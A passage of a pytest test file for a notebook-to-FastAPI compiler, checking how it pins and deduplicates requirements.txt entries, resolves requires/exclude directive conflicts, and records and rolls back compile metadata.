        nbformat.write(notebook, f)

    output_dir = tmp_path / "generated"

    compile_notebook(str(notebook_path), str(output_dir))

    requirements = (output_dir / "requirements.txt").read_text(
        encoding="utf-8"
    )
    dep_names = {line.split("==")[0] for line in requirements.split()}

    assert "python-dotenv" in dep_names
    assert "dotenv" not in dep_names


def test_requirements_omits_watchdog(tmp_path):
    """watchdog is a dependency of this tool's own `serve` command (hot
    recompilation while developing locally) -- the generated app itself
    never imports it (see generator/api_generator.py). Before this fix,
    every compiled app shipped it as an unused line in requirements.txt
    and, from there, an unused package baked into its Docker image.
    """

    notebook = nbformat.v4.new_notebook()
    notebook.cells.append(
        nbformat.v4.new_code_cell(
            "def add(a: int, b: int) -> int:\n    return a + b\n"
        )
    )

    notebook_path = tmp_path / "nb.ipynb"
    with open(notebook_path, "w", encoding="utf-8") as f:
        nbformat.write(notebook, f)

    output_dir = tmp_path / "generated"
    compile_notebook(str(notebook_path), str(output_dir))

    requirements = (output_dir / "requirements.txt").read_text(encoding="utf-8")

    assert "watchdog" not in requirements


def test_requirements_pins_core_dependencies_to_installed_versions(tmp_path):

    import importlib.metadata

    notebook = nbformat.v4.new_notebook()
    notebook.cells.append(
        nbformat.v4.new_code_cell(
            "def add(a: int, b: int) -> int:\n    return a + b\n"
        )
    )

    notebook_path = tmp_path / "nb.ipynb"
    with open(notebook_path, "w", encoding="utf-8") as f:
        nbformat.write(notebook, f)

    output_dir = tmp_path / "generated"
    compile_notebook(str(notebook_path), str(output_dir))

    requirements = (output_dir / "requirements.txt").read_text(encoding="utf-8")
    lines = set(requirements.split())

    for package in ("fastapi", "uvicorn", "pydantic"):
        installed_version = importlib.metadata.version(package)
        assert f"{package}=={installed_version}" in lines


def test_requirements_pins_a_notebook_dependency_installed_in_this_environment(
    tmp_path
):
    """Without pinning, requirements.txt just listed the bare package
    name -- `pip install -r requirements.txt` at deploy time would then
    resolve whatever the latest release happens to be, not the version
    the notebook was actually compiled and tested against.

    Uses nbformat as the notebook's import: it's a hard dependency of
    this very test file (imported at the top), so it's guaranteed
    installed in any environment capable of running this suite at all --
    unlike pandas, which this test used before and which isn't listed in
    the project's requirements.txt, so it's absent in a clean CI install
    and importlib.metadata.version() raised PackageNotFoundError there
    (confirmed: this test only ever passed locally by accident, because
    pandas happened to already be installed in that environment for
    unrelated reasons).
    """

    import importlib.metadata

    notebook = nbformat.v4.new_notebook()
    notebook.cells.append(
        nbformat.v4.new_code_cell(
            "import nbformat\n\n"
            "def summarize(count: int) -> int:\n    return count * 2\n"
        )
    )

    notebook_path = tmp_path / "nb.ipynb"
    with open(notebook_path, "w", encoding="utf-8") as f:
        nbformat.write(notebook, f)

    output_dir = tmp_path / "generated"
    compile_notebook(str(notebook_path), str(output_dir))

    requirements = (output_dir / "requirements.txt").read_text(encoding="utf-8")

    installed_nbformat_version = importlib.metadata.version("nbformat")
    assert f"nbformat=={installed_nbformat_version}" in requirements.split()


def test_requirements_falls_back_to_a_bare_name_for_an_uninstalled_dependency(
    tmp_path
):
    """A notebook can import a third-party library the machine compiling
    it doesn't happen to have installed -- this tool has no way to look up
    a version it can't introspect, so the previous, unpinned behavior
    (just the bare name) must still be used instead of failing the
    compile outright.
    """

    notebook = nbformat.v4.new_notebook()
    notebook.cells.append(
        nbformat.v4.new_code_cell(
            "import definitely_not_installed_pkg_hopefully\n\n"
            "def noop() -> int:\n    return 1\n"
        )
    )

    notebook_path = tmp_path / "nb.ipynb"
    with open(notebook_path, "w", encoding="utf-8") as f:
        nbformat.write(notebook, f)

    output_dir = tmp_path / "generated"
    compile_notebook(str(notebook_path), str(output_dir))

    requirements = (output_dir / "requirements.txt").read_text(encoding="utf-8")
    lines = set(requirements.split())

    assert "definitely_not_installed_pkg_hopefully" in lines


def test_pinned_requirement_helper_pins_an_installed_package():

    import importlib.metadata

    from backend.compiler import _pinned_requirement

    assert _pinned_requirement("pytest") == f"pytest=={importlib.metadata.version('pytest')}"


def test_pinned_requirement_helper_falls_back_for_an_unknown_package():

    from backend.compiler import _pinned_requirement

    assert _pinned_requirement("definitely_not_a_real_package_xyz") == (
        "definitely_not_a_real_package_xyz"
    )


def test_pinned_requirement_helper_strips_a_pep440_local_version_segment(monkeypatch):
    """PyPI rejects any upload whose version contains a "+" (PEP 440's
    local version segment) -- it exists specifically to distinguish a
    locally-modified build (a CUDA-specific wheel, a setuptools-scm/git
    "+dirty" build, an editable install, ...) from the public release it's
    based on, never to be redistributed itself. Pinning the exact local
    version importlib.metadata.version() reports bakes an unresolvable
    "package==version+local" line into requirements.txt: confirmed
    reproduced against a real `pip install` of exactly this kind of pin,
    which fails with "No matching distribution found for ...".
    """

    import backend.compiler as compiler_module

    monkeypatch.setattr(
        compiler_module.importlib.metadata,
        "version",
        lambda package_name: "2.1.0+cu121",
    )

    assert compiler_module._pinned_requirement("torch_local_version_test") == (
        "torch_local_version_test==2.1.0"
    )


def test_pinned_requirement_helper_leaves_an_ordinary_version_untouched(monkeypatch):
    """The common case -- no "+" in the reported version at all -- must
    behave exactly as before: pinned to the full version string, unchanged.
    """

    import backend.compiler as compiler_module

    monkeypatch.setattr(
        compiler_module.importlib.metadata,
        "version",
        lambda package_name: "1.2.3",
    )

    assert compiler_module._pinned_requirement("ordinary_version_test") == (
        "ordinary_version_test==1.2.3"
    )


def test_requirements_strips_a_local_version_segment_from_a_pinned_dependency(
    tmp_path, monkeypatch
):
    """End-to-end: a notebook importing a package whose installed version
    happens to carry a PEP 440 local version segment must still get a
    requirements.txt pin that `pip install` can actually resolve, not the
    unresolvable exact local build.
    """

    import backend.compiler as compiler_module

    real_version = compiler_module.importlib.metadata.version

    def fake_version(package_name):
        if package_name == "local_version_dependency_test":
            return "0.1.0+dirty"
        return real_version(package_name)

    monkeypatch.setattr(compiler_module.importlib.metadata, "version", fake_version)
    monkeypatch.setattr(
        compiler_module,
        "distribution_name_for_import",
        lambda import_name: (
            "local_version_dependency_test"
            if import_name == "local_version_dependency_test"
            else import_name
        ),
    )

    notebook = nbformat.v4.new_notebook()
    notebook.cells.append(
        nbformat.v4.new_code_cell(
            "import local_version_dependency_test\n\n"
            "def noop() -> int:\n    return 1\n"
        )
    )

    notebook_path = tmp_path / "nb.ipynb"
    with open(notebook_path, "w", encoding="utf-8") as f:
        nbformat.write(notebook, f)

    output_dir = tmp_path / "generated"
    compile_notebook(str(notebook_path), str(output_dir))

    requirements = (output_dir / "requirements.txt").read_text(encoding="utf-8")
    lines = set(requirements.split())

    assert "local_version_dependency_test==0.1.0" in lines
    assert "local_version_dependency_test==0.1.0+dirty" not in lines
    assert not any("+dirty" in line for line in lines)


def test_resolve_requirements_drops_the_auto_detected_line_that_conflicts_with_an_explicit_one():
    """A notebook importing a package directly while also declaring
    "# notebook-to-api: requires <same-package>==<version>" (to pin a
    specific version this tool's own auto-resolution wouldn't otherwise
    choose) previously got *both* lines written to requirements.txt --
    confirmed exploitable: two version-pinned lines for the same
    distribution is a requirement pip refuses outright ("Double
    requirement given"), breaking `deploy`'s own Docker build over
    exactly the kind of explicit override this directive exists to let a
    notebook author make. The explicit line must win.
    """

    requirements = resolve_requirements(
        ["numpy"], explicit_requirements=["numpy==1.24.0"]
    )

    numpy_lines = [line for line in requirements if line.split("==")[0] == "numpy"]
    assert numpy_lines == ["numpy==1.24.0"]


def test_resolve_requirements_conflict_detection_is_case_insensitive():
    """PyPI distribution names are themselves case-insensitive -- pip
    normalizes "NumPy"/"numpy"/"nUmPy" to the identical project -- so a
    directive spelled differently than distribution_name_for_import's
    own resolved name must still be recognized as the same package.
    """

    requirements = resolve_requirements(
        ["numpy"], explicit_requirements=["NumPy==1.24.0"]
    )

    numpy_lines = [
        line for line in requirements if line.lower().split("==")[0] == "numpy"
    ]
    assert numpy_lines == ["NumPy==1.24.0"]


def test_resolve_requirements_conflict_detection_normalizes_hyphens_and_underscores(
    monkeypatch,
):
    """PyPI normalizes "-"/"_"/"." runs in a project name to a single "-"
    (PEP 503), not just case -- "python-dateutil" and "python_dateutil"
    are the identical distribution to pip. Confirmed exploitable with
    only case-folding (what this check used to do): a notebook `import
    dateutil` (auto-resolving to "python-dateutil" via
    distribution_name_for_import) alongside its own "# notebook-to-api:
    requires python_dateutil==2.9.0" -- an entirely ordinary, pip-valid
    way to spell that pin -- produced *both* "python-dateutil==<auto>"
    and "python_dateutil==2.9.0" in requirements.txt, the identical
    "Double requirement given" pip failure this same conflict-detection
    already exists to prevent, just reproduced through a separator
    difference instead of a case one. distribution_name_for_import is
    monkeypatched here (not a real installed package) so this test's own
    result doesn't depend on what happens to be installed in whatever
    environment runs it.
    """
    import backend.compiler as compiler_module

    monkeypatch.setattr(
        compiler_module,
        "distribution_name_for_import",
        lambda import_name: (
            "python-dateutil" if import_name == "dateutil" else import_name
        ),
    )

    requirements = resolve_requirements(
        ["dateutil"], explicit_requirements=["python_dateutil==2.9.0"]
    )

    dateutil_lines = [
        line for line in requirements
        if _normalize_distribution_name(line.split("==")[0]) == "python-dateutil"
    ]
    assert dateutil_lines == ["python_dateutil==2.9.0"]


def test_resolve_requirements_keeps_auto_detected_lines_with_no_explicit_conflict():

    requirements = resolve_requirements(
        ["requests"], explicit_requirements=["a-private-pkg==1.0.0"]
    )

    assert any(line.startswith("requests") for line in requirements)
    assert "a-private-pkg==1.0.0" in requirements


def test_resolve_requirements_raises_when_an_explicit_requirement_conflicts_with_an_exclude(
    monkeypatch,
):
    """Confirmed exploitable before this fix: extract_third_party_imports
    already drops an excluded import from the auto-detected side, but a
    stale/leftover "# notebook-to-api: requires numpy==1.24.0" left
    behind after adding "# notebook-to-api: exclude numpy" (e.g. numpy
    already vendored into a custom base image) still made it into
    requirements.txt unfiltered -- silently overriding the author's own
    explicit opt-out.
    """
    import backend.compiler as compiler_module

    monkeypatch.setattr(
        compiler_module, "distribution_name_for_import", lambda name: name
    )

    with pytest.raises(ValueError, match="exclude numpy"):
        resolve_requirements(
            [], explicit_requirements=["numpy==1.24.0"],
            excluded_imports={"numpy"},
        )


def test_resolve_requirements_exclude_conflict_resolves_distribution_name(
    monkeypatch,
):
    """"exclude" names a raw *import* name ("cv2") while "requires" names
    a PyPI *distribution* name ("opencv-python") -- the two frequently
    differ (see distribution_name_for_import), so the conflict check must
    resolve "cv2" through it rather than comparing literal text.
    """
    import backend.compiler as compiler_module

    monkeypatch.setattr(
        compiler_module,
        "distribution_name_for_import",
        lambda name: "opencv-python" if name == "cv2" else name,
    )

    with pytest.raises(ValueError, match="exclude cv2"):
        resolve_requirements(
            [], explicit_requirements=["opencv-python==4.9.0.80"],
            excluded_imports={"cv2"},
        )


def test_resolve_requirements_no_conflict_when_excluded_import_is_unrelated():

    requirements = resolve_requirements(
        ["requests"], explicit_requirements=["numpy==1.24.0"],
        excluded_imports={"pytest"},
    )

    assert "numpy==1.24.0" in requirements


def test_compile_raises_when_a_requires_directive_conflicts_with_an_exclude_directive(
    tmp_path
):

    notebook = nbformat.v4.new_notebook()

    notebook.cells.append(
        nbformat.v4.new_code_cell(
            "# notebook-to-api: exclude numpy\n"
            "# notebook-to-api: requires numpy==1.24.0\n"
            "import numpy\n\n"
            "def process(x: int) -> int:\n    return x\n"
        )
    )

    notebook_path = tmp_path / "nb.ipynb"

    with open(notebook_path, "w", encoding="utf-8") as f:
        nbformat.write(notebook, f)

    with pytest.raises(ValueError, match="exclude numpy"):
        compile_notebook_to_api(str(notebook_path), str(tmp_path / "generated"))


def test_compile_drops_the_auto_detected_dependency_that_conflicts_with_an_explicit_pin(
    tmp_path
):
    """Uses python-multipart the same way
    test_requirements_resolves_an_import_name_to_its_actual_distribution_name
    (below) does: its import name ("multipart") differs from its
    distribution name ("python-multipart") -- so the explicit directive
    here, naming the *distribution*, must still suppress the
    auto-detected import's own resolved "python-multipart==<installed>"
    line, not just an exact-text match against the raw import name.
    """

    notebook = nbformat.v4.new_notebook()
    notebook.cells.append(
        nbformat.v4.new_code_cell(
            "# notebook-to-api: requires python-multipart==999.0.0\n"
            "import multipart\n\n"
            "def noop() -> int:\n    return 1\n"
        )
    )

    notebook_path = tmp_path / "nb.ipynb"
    with open(notebook_path, "w", encoding="utf-8") as f:
        nbformat.write(notebook, f)

    output_dir = tmp_path / "generated"
    compile_notebook(str(notebook_path), str(output_dir))

    requirements = (output_dir / "requirements.txt").read_text(encoding="utf-8")
    lines = requirements.split()

    multipart_lines = [
        line for line in lines if line.split("==")[0] == "python-multipart"
    ]
    assert multipart_lines == ["python-multipart==999.0.0"]


def test_compile_raises_for_conflicting_explicit_requirement_directives(tmp_path):

    notebook = nbformat.v4.new_notebook()
    notebook.cells.append(
        nbformat.v4.new_code_cell(
            "# notebook-to-api: requires numpy==1.24.0\n"
            "# notebook-to-api: requires numpy==1.26.0\n"
            "def noop() -> int:\n    return 1\n"
        )
    )

    notebook_path = tmp_path / "nb.ipynb"
    with open(notebook_path, "w", encoding="utf-8") as f:
        nbformat.write(notebook, f)

    output_dir = tmp_path / "generated"

    with pytest.raises(ValueError, match="numpy"):
        compile_notebook(str(notebook_path), str(output_dir))


def test_compile_with_conflicting_requirements_does_not_corrupt_a_previous_good_compile(
    tmp_path
):
    """Mirrors the identical "output_dir left in an inconsistent state"
    regression compile_notebook_to_api's own comment above (right before
    generate_fastapi_code is called) already documents fixing for a
    ReservedFunctionNameError -- this closes the same class of bug for a
    conflicting-requirements notebook: recompiling a working app with one
    must leave every file from the last working compile completely
    untouched, not a torn mix of the old app.py/Dockerfile alongside a
    requirements.txt already rewritten from the failing notebook.
    """

    good_notebook = nbformat.v4.new_notebook()
    good_notebook.cells.append(
        nbformat.v4.new_code_cell("def add(a: int, b: int) -> int:\n    return a + b\n")
    )
    good_notebook_path = tmp_path / "good.ipynb"
    with open(good_notebook_path, "w", encoding="utf-8") as f:
        nbformat.write(good_notebook, f)

    output_dir = tmp_path / "generated"
    compile_notebook(str(good_notebook_path), str(output_dir))

    app_py_before = (output_dir / "app.py").read_text(encoding="utf-8")
    requirements_before = (output_dir / "requirements.txt").read_text(encoding="utf-8")

    bad_notebook = nbformat.v4.new_notebook()
    bad_notebook.cells.append(
        nbformat.v4.new_code_cell(
            "# notebook-to-api: requires numpy==1.24.0\n"
            "# notebook-to-api: requires numpy==1.26.0\n"
            "def multiply(a: int, b: int) -> int:\n    return a * b\n"
        )
    )
    bad_notebook_path = tmp_path / "bad.ipynb"
    with open(bad_notebook_path, "w", encoding="utf-8") as f:
        nbformat.write(bad_notebook, f)

    with pytest.raises(ValueError, match="numpy"):
        compile_notebook(str(bad_notebook_path), str(output_dir))

    assert (output_dir / "app.py").read_text(encoding="utf-8") == app_py_before
    assert (
        (output_dir / "requirements.txt").read_text(encoding="utf-8")
        == requirements_before
    )


def test_requirements_resolves_an_import_name_to_its_actual_distribution_name(
    tmp_path
):
    """A notebook's `import` statement names a *module*, not necessarily
    the PyPI *distribution* that provides it -- `pip install <name>` only
    works for the latter, and the two frequently differ. Before this,
    write_requirements wrote the raw import name straight into
    requirements.txt unchanged, so `pip install -r requirements.txt` --
    and from there every `deploy`/`docker build` -- failed outright for
    any notebook using one of these.

    Uses python-multipart as the notebook's import: its import name
    ("multipart") differs from its distribution name ("python-multipart"),
    and it's a direct, guaranteed dependency of this very project (see
    requirements.txt) -- reliably installed in any environment capable of
    running this suite at all, the same reliability rationale
    test_requirements_pins_a_notebook_dependency_installed_in_this_environment
    (just above) already documents for its own choice of nbformat.
    """

    import importlib.metadata

    notebook = nbformat.v4.new_notebook()
    notebook.cells.append(
        nbformat.v4.new_code_cell(
            "import multipart\n\n"
            "def noop() -> int:\n    return 1\n"
        )
    )

    notebook_path = tmp_path / "nb.ipynb"
    with open(notebook_path, "w", encoding="utf-8") as f:
        nbformat.write(notebook, f)

    output_dir = tmp_path / "generated"
    compile_notebook(str(notebook_path), str(output_dir))

    requirements = (output_dir / "requirements.txt").read_text(encoding="utf-8")
    lines = set(requirements.split())

    installed_version = importlib.metadata.version("python-multipart")
    assert f"python-multipart=={installed_version}" in lines
    # Must not also (or instead) list the raw, uninstallable import name.
    assert "multipart" not in lines
    assert not any(line.startswith("multipart==") for line in lines)


def test_requirements_deduplicates_distinct_imports_resolving_to_the_same_distribution(
    tmp_path, monkeypatch
):
    """Two distinct import names occasionally resolve to the same PyPI
    distribution (e.g. "attr" and "attrs" are both provided by the
    "attrs" distribution) -- this must not write a duplicate
    requirements.txt line for it.
    """

    import backend.compiler as compiler_module

    monkeypatch.setattr(
        compiler_module,
        "distribution_name_for_import",
        lambda import_name: "shared_distribution_test_pkg",
    )

    notebook = nbformat.v4.new_notebook()
    notebook.cells.append(
        nbformat.v4.new_code_cell(
            "import alias_one\n"
            "import alias_two\n\n"
            "def noop() -> int:\n    return 1\n"
        )
    )

    notebook_path = tmp_path / "nb.ipynb"
    with open(notebook_path, "w", encoding="utf-8") as f:
        nbformat.write(notebook, f)

    output_dir = tmp_path / "generated"
    compile_notebook(str(notebook_path), str(output_dir))

    requirements = (output_dir / "requirements.txt").read_text(encoding="utf-8")
    lines = requirements.split()

    assert lines.count("shared_distribution_test_pkg") == 1


def test_distribution_name_for_import_helper_resolves_a_known_alias():

    from backend.compiler import distribution_name_for_import

    assert distribution_name_for_import("multipart") == "python-multipart"


def test_distribution_name_for_import_helper_falls_back_for_an_unknown_import():

    from backend.compiler import distribution_name_for_import

    assert distribution_name_for_import("definitely_not_a_real_import_xyz") == (
        "definitely_not_a_real_import_xyz"
    )


def test_compile_writes_metadata_recording_the_source_notebook(tmp_path):
    """Nothing on disk (or via the API) previously recorded which
    notebook produced a given `generated/` output -- GET /api/notebooks
    had no way to say "this is the one currently compiled" as a result
    (see test_list_notebooks_marks_the_currently_compiled_notebook in
    test_upload_routes.py).
    """

    import json

    from backend.compiler import COMPILE_METADATA_FILENAME

    notebook = nbformat.v4.new_notebook()
    notebook.cells.append(
        nbformat.v4.new_code_cell(
            "def add(a: int, b: int) -> int:\n    return a + b\n"
        )
    )

    notebook_path = tmp_path / "nb.ipynb"
    with open(notebook_path, "w", encoding="utf-8") as f:
        nbformat.write(notebook, f)

    output_dir = tmp_path / "generated"
    compile_notebook(str(notebook_path), str(output_dir))

    metadata_path = output_dir / COMPILE_METADATA_FILENAME
    assert metadata_path.exists()

    metadata = json.loads(metadata_path.read_text(encoding="utf-8"))

    assert metadata["source_notebook"] == str(notebook_path.resolve())
    assert "compiled_at" in metadata

    # Must be a real, parseable ISO 8601 UTC timestamp, not just any string.
    from datetime import datetime
    parsed = datetime.fromisoformat(metadata["compiled_at"])
    assert parsed.tzinfo is not None


def test_compile_metadata_records_an_absolute_path_even_for_a_relative_input(
    tmp_path, monkeypatch
):

    import json

    from backend.compiler import COMPILE_METADATA_FILENAME

    notebook = nbformat.v4.new_notebook()
    notebook.cells.append(
        nbformat.v4.new_code_cell(
            "def add(a: int, b: int) -> int:\n    return a + b\n"
        )
    )

    notebook_path = tmp_path / "nb.ipynb"
    with open(notebook_path, "w", encoding="utf-8") as f:
        nbformat.write(notebook, f)

    monkeypatch.chdir(tmp_path)

    compile_notebook("nb.ipynb", "built")

    metadata_path = Path("built") / COMPILE_METADATA_FILENAME
    metadata = json.loads(metadata_path.read_text(encoding="utf-8"))

    assert Path(metadata["source_notebook"]).is_absolute()
    assert Path(metadata["source_notebook"]) == notebook_path.resolve()


def test_compile_notebook_with_a_source_notebook_path_records_it_but_hashes_the_compiled_content(
    tmp_path,
):
    """compile_notebook's own "source_notebook_path" -- used by POST
    /api/compile's "version_id" (backend/routes/upload.py) to compile one
    of a notebook's own previously snapshotted versions without restoring
    it over the notebook's current content -- must record the *real*
    notebook as "source_notebook" while hashing the content that actually
    got compiled (the version snapshot), not the real notebook's own
    current (different) content.
    """

    import json

    from backend.compiler import COMPILE_METADATA_FILENAME, hash_notebook_file

    real_notebook = nbformat.v4.new_notebook()
    real_notebook.cells.append(
        nbformat.v4.new_code_cell(
            "def multiply(a: int, b: int) -> int:\n    return a * b\n"
        )
    )
    real_notebook_path = tmp_path / "nb.ipynb"
    with open(real_notebook_path, "w", encoding="utf-8") as f:
        nbformat.write(real_notebook, f)

    old_version = nbformat.v4.new_notebook()
    old_version.cells.append(
        nbformat.v4.new_code_cell(
            "def add(a: int, b: int) -> int:\n    return a + b\n"
        )
    )
    old_version_path = tmp_path / "nb_v1.ipynb"
    with open(old_version_path, "w", encoding="utf-8") as f:
        nbformat.write(old_version, f)

    output_dir = tmp_path / "generated"
    compile_notebook(
        str(old_version_path),
        str(output_dir),
        source_notebook_path=str(real_notebook_path),
    )

    app_code = (output_dir / "app.py").read_text(encoding="utf-8")
    assert "add" in app_code
    assert "multiply" not in app_code

    metadata_path = output_dir / COMPILE_METADATA_FILENAME
    metadata = json.loads(metadata_path.read_text(encoding="utf-8"))

    assert metadata["source_notebook"] == str(real_notebook_path.resolve())
    assert metadata["source_notebook_sha256"] == hash_notebook_file(str(old_version_path))
    assert metadata["source_notebook_sha256"] != hash_notebook_file(str(real_notebook_path))


def test_compile_notebook_records_the_given_version_id(tmp_path):

    import json

    from backend.compiler import COMPILE_METADATA_FILENAME

    notebook = nbformat.v4.new_notebook()
    notebook.cells.append(
        nbformat.v4.new_code_cell("def add(a: int, b: int) -> int:\n    return a + b\n")
    )
    notebook_path = tmp_path / "nb.ipynb"
    with open(notebook_path, "w", encoding="utf-8") as f:
        nbformat.write(notebook, f)

    output_dir = tmp_path / "generated"
    compile_notebook(
        str(notebook_path), str(output_dir), version_id="20260101T000000000000_abcd.ipynb",
    )

    metadata_path = output_dir / COMPILE_METADATA_FILENAME
    metadata = json.loads(metadata_path.read_text(encoding="utf-8"))

    assert metadata["compiled_version_id"] == "20260101T000000000000_abcd.ipynb"


def test_compile_notebook_records_a_null_version_id_by_default(tmp_path):

    import json

    from backend.compiler import COMPILE_METADATA_FILENAME

    notebook = nbformat.v4.new_notebook()
    notebook.cells.append(
        nbformat.v4.new_code_cell("def add(a: int, b: int) -> int:\n    return a + b\n")
    )
    notebook_path = tmp_path / "nb.ipynb"
    with open(notebook_path, "w", encoding="utf-8") as f:
        nbformat.write(notebook, f)

    output_dir = tmp_path / "generated"
    compile_notebook(str(notebook_path), str(output_dir))

    metadata_path = output_dir / COMPILE_METADATA_FILENAME
    metadata = json.loads(metadata_path.read_text(encoding="utf-8"))

    assert metadata["compiled_version_id"] is None


def test_recompiling_overwrites_the_previous_compile_metadata(tmp_path):

    import json

    from backend.compiler import COMPILE_METADATA_FILENAME

    def _make_notebook(path, source):
        notebook = nbformat.v4.new_notebook()
        notebook.cells.append(nbformat.v4.new_code_cell(source))
        with open(path, "w", encoding="utf-8") as f:
            nbformat.write(notebook, f)

    notebook_a = tmp_path / "a.ipynb"
    notebook_b = tmp_path / "b.ipynb"
    _make_notebook(notebook_a, "def add(a: int, b: int) -> int:\n    return a + b\n")
    _make_notebook(notebook_b, "def sub(a: int, b: int) -> int:\n    return a - b\n")

    output_dir = tmp_path / "generated"

    compile_notebook(str(notebook_a), str(output_dir))
    compile_notebook(str(notebook_b), str(output_dir))

    metadata_path = output_dir / COMPILE_METADATA_FILENAME
    metadata = json.loads(metadata_path.read_text(encoding="utf-8"))

    assert metadata["source_notebook"] == str(notebook_b.resolve())


def test_recompile_restores_the_previous_app_and_metadata_when_a_later_write_step_fails(
    tmp_path, monkeypatch
):
    """app.py (and its runtime module) are written before Dockerfile/
    .dockerignore generation and write_compile_metadata -- so a failure in
    any of those three later steps (a real disk/permission failure; here
    simulated via generate_dockerfile) previously left app.py already
    reflecting the *new* notebook while .compile_metadata.json, untouched,
    still described whichever notebook the *previous* successful compile
    actually produced it for. That's not merely stale, it's silently
    wrong: every metadata-driven consumer (GET /api/notebooks'
    "currently_compiled"/"compiled_at"/"notebook_changed_since_compile",
    GET /api/generated's "source_notebook_filename"/
    "source_notebook_exists") would confidently report the wrong notebook
    as the one actually being served, with nothing to indicate the
    mismatch. Confirmed reproduced before this fix: recompiling a working
    "add" app with a notebook exposing "multiply" while generate_dockerfile
    was made to raise left the runtime module already containing only
    "multiply", with .compile_metadata.json's "source_notebook" still
    naming the "add" notebook.
    """

    import backend.compiler as compiler_module

    def _make_notebook(path, source):
        notebook = nbformat.v4.new_notebook()
        notebook.cells.append(nbformat.v4.new_code_cell(source))
        with open(path, "w", encoding="utf-8") as f:
            nbformat.write(notebook, f)

    notebook_a = tmp_path / "add.ipynb"
    notebook_b = tmp_path / "multiply.ipynb"
    _make_notebook(notebook_a, "def add(a: int, b: int) -> int:\n    return a + b\n")
    _make_notebook(
        notebook_b, "def multiply(a: int, b: int) -> int:\n    return a * b\n"
    )

    output_dir = tmp_path / "generated"

    # First, a genuinely successful compile.
    compile_notebook(str(notebook_a), str(output_dir))

    metadata_path = output_dir / compiler_module.COMPILE_METADATA_FILENAME
    assert metadata_path.is_file()

    # Now recompile with a different notebook, but make the post-app.py
    # Dockerfile generation step fail -- standing in for a real
    # disk/permission failure at that point.
    monkeypatch.setattr(
        compiler_module,
        "generate_dockerfile",
        lambda *args, **kwargs: (_ for _ in ()).throw(
            PermissionError("simulated disk failure")
        ),
    )

    with pytest.raises(PermissionError):
        compile_notebook(str(notebook_b), str(output_dir))

    # The whole previous app is back: its code and the metadata describing it agree, and name the old notebook.
    runtime_module_source = (
        output_dir / "runtime" / "notebook_module.py"
    ).read_text(encoding="utf-8")
    assert "def add(" in runtime_module_source
    assert "def multiply(" not in runtime_module_source
    assert json.loads(metadata_path.read_text(encoding="utf-8"))["source_notebook"].endswith("add.ipynb")


def test_first_ever_compile_failing_at_a_post_app_py_step_leaves_no_metadata_file(
    tmp_path, monkeypatch
):
    """The no-previous-compile case: there's no stale metadata file to
    remove (none was ever written), so this must be a clean no-op rather
    than crashing trying to remove a file that was never there.
    """

    import backend.compiler as compiler_module

    notebook = tmp_path / "nb.ipynb"
    nb = nbformat.v4.new_notebook()
    nb.cells.append(
        nbformat.v4.new_code_cell("def add(a: int, b: int) -> int:\n    return a + b\n")
    )
    with open(notebook, "w", encoding="utf-8") as f:
        nbformat.write(nb, f)

    output_dir = tmp_path / "generated"

    monkeypatch.setattr(
        compiler_module,
        "generate_dockerfile",
        lambda *args, **kwargs: (_ for _ in ()).throw(
            PermissionError("simulated disk failure")
        ),
    )

    with pytest.raises(PermissionError):
        compile_notebook(str(notebook), str(output_dir))

    assert not (output_dir / compiler_module.COMPILE_METADATA_FILENAME).exists()


def test_hash_notebook_file_is_deterministic_and_content_sensitive(tmp_path):

    from backend.compiler import hash_notebook_file

    notebook_a = tmp_path / "a.ipynb"
    notebook_a.write_text('{"cells": []}', encoding="utf-8")

    notebook_a_copy = tmp_path / "a_copy.ipynb"
    notebook_a_copy.write_text('{"cells": []}', encoding="utf-8")

    notebook_b = tmp_path / "b.ipynb"
    notebook_b.write_text('{"cells": [1]}', encoding="utf-8")

    # Same content (even in a different file) -> same hash.
    assert hash_notebook_file(notebook_a) == hash_notebook_file(notebook_a_copy)
    # Different content -> different hash.
    assert hash_notebook_file(notebook_a) != hash_notebook_file(notebook_b)
    # A plain hex sha256 digest, not some other encoding.
    digest = hash_notebook_file(notebook_a)
    assert len(digest) == 64
    int(digest, 16)  # must not raise


def test_compile_metadata_records_the_source_notebooks_content_hash(tmp_path):
    """Closes the gap left by write_compile_metadata recording only
    *which* notebook was compiled: even knowing that, there was no way to
    tell whether the notebook had since been edited and re-uploaded,
    leaving the currently-served app silently stale relative to it (see
    test_list_notebooks_flags_a_notebook_changed_since_its_last_compile
    in test_upload_routes.py for the end-to-end behavior this enables).
    """

    import json

    from backend.compiler import COMPILE_METADATA_FILENAME, hash_notebook_file

    notebook = nbformat.v4.new_notebook()
    notebook.cells.append(
        nbformat.v4.new_code_cell(
            "def add(a: int, b: int) -> int:\n    return a + b\n"
        )
    )

    notebook_path = tmp_path / "nb.ipynb"
    with open(notebook_path, "w", encoding="utf-8") as f:
        nbformat.write(notebook, f)

    output_dir = tmp_path / "generated"
    compile_notebook(str(notebook_path), str(output_dir))

    metadata_path = output_dir / COMPILE_METADATA_FILENAME
    metadata = json.loads(metadata_path.read_text(encoding="utf-8"))

    assert metadata["source_notebook_sha256"] == hash_notebook_file(notebook_path)


def test_compile_metadata_records_generated_files_sha256(tmp_path):
    """The output-side counterpart to source_notebook_sha256 above: a
    baseline hash over the compile-produced files themselves (app.py,
    requirements.txt, Dockerfile, ...), recorded at the very end of a
    successful compile so a later caller can tell whether the *compiled
    output* has since been hand-edited on the server, not just whether
    the source notebook has.
    """

    import json

    from backend.compiler import COMPILE_METADATA_FILENAME, _generated_files_sha256

    notebook = nbformat.v4.new_notebook()
    notebook.cells.append(
        nbformat.v4.new_code_cell(
            "def add(a: int, b: int) -> int:\n    return a + b\n"
        )
    )

    notebook_path = tmp_path / "nb.ipynb"
    with open(notebook_path, "w", encoding="utf-8") as f:
        nbformat.write(notebook, f)

    output_dir = tmp_path / "generated"
    compile_notebook(str(notebook_path), str(output_dir))

    metadata_path = output_dir / COMPILE_METADATA_FILENAME
    metadata = json.loads(metadata_path.read_text(encoding="utf-8"))

    assert metadata["generated_files_sha256"] == _generated_files_sha256(str(output_dir))


def test_generated_files_sha256_changes_when_a_generated_file_is_hand_edited(tmp_path):

    from backend.compiler import _generated_files_sha256

    notebook = nbformat.v4.new_notebook()
    notebook.cells.append(
        nbformat.v4.new_code_cell(
            "def add(a: int, b: int) -> int:\n    return a + b\n"
        )
    )

    notebook_path = tmp_path / "nb.ipynb"
    with open(notebook_path, "w", encoding="utf-8") as f:
        nbformat.write(notebook, f)

    output_dir = tmp_path / "generated"
    compile_notebook(str(notebook_path), str(output_dir))

    baseline = _generated_files_sha256(str(output_dir))

    (output_dir / "requirements.txt").write_text(
        "fastapi==0.0.0\n", encoding="utf-8"
    )

